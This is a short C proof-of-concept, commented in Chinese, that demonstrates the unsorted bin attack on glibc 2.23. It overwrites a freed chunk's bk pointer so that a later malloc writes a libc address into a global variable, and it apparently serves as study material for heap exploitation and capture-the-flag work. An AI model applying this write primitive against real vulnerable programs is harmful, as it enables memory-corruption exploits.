/* Unsorted Bin Attack 原理验证（glibc 2.23）
 * 控制 unsorted bin 中 chunk 的 bk，让 malloc 把 unsorted bin 头地址
 * 写入任意目标地址。这里的目标是全局变量（与 magic heap 的 magic 同理）。
 * 编译：gcc unsorted_demo.c -o unsorted_demo
 */
#include <stdio.h>
#include <stdlib.h>

unsigned long target = 0x11111111UL;

int main(void) {
    setvbuf(stdout, NULL, _IONBF, 0);   /* 避免 printf 在 free 之后触发 malloc */
    unsigned long *p = malloc(400);

    malloc(500);                 /* 防止与 top chunk 合并 */
    free(p);                     /* p 进入 unsorted bin */

    printf("target before : %#lx\n", target);
    printf("p[0] (fd)     : %p\n", (void *)p[0]);
    printf("p[1] (bk)     : %p\n", (void *)p[1]);

    /* 模拟漏洞：覆盖 free chunk 的 bk 指针 */
    p[1] = (unsigned long)(&target - 2);

    malloc(400);                 /* 触发 bck->fd = unsorted_chunks(av) */
    printf("target after  : %#lx\n", target);
    return 0;
}
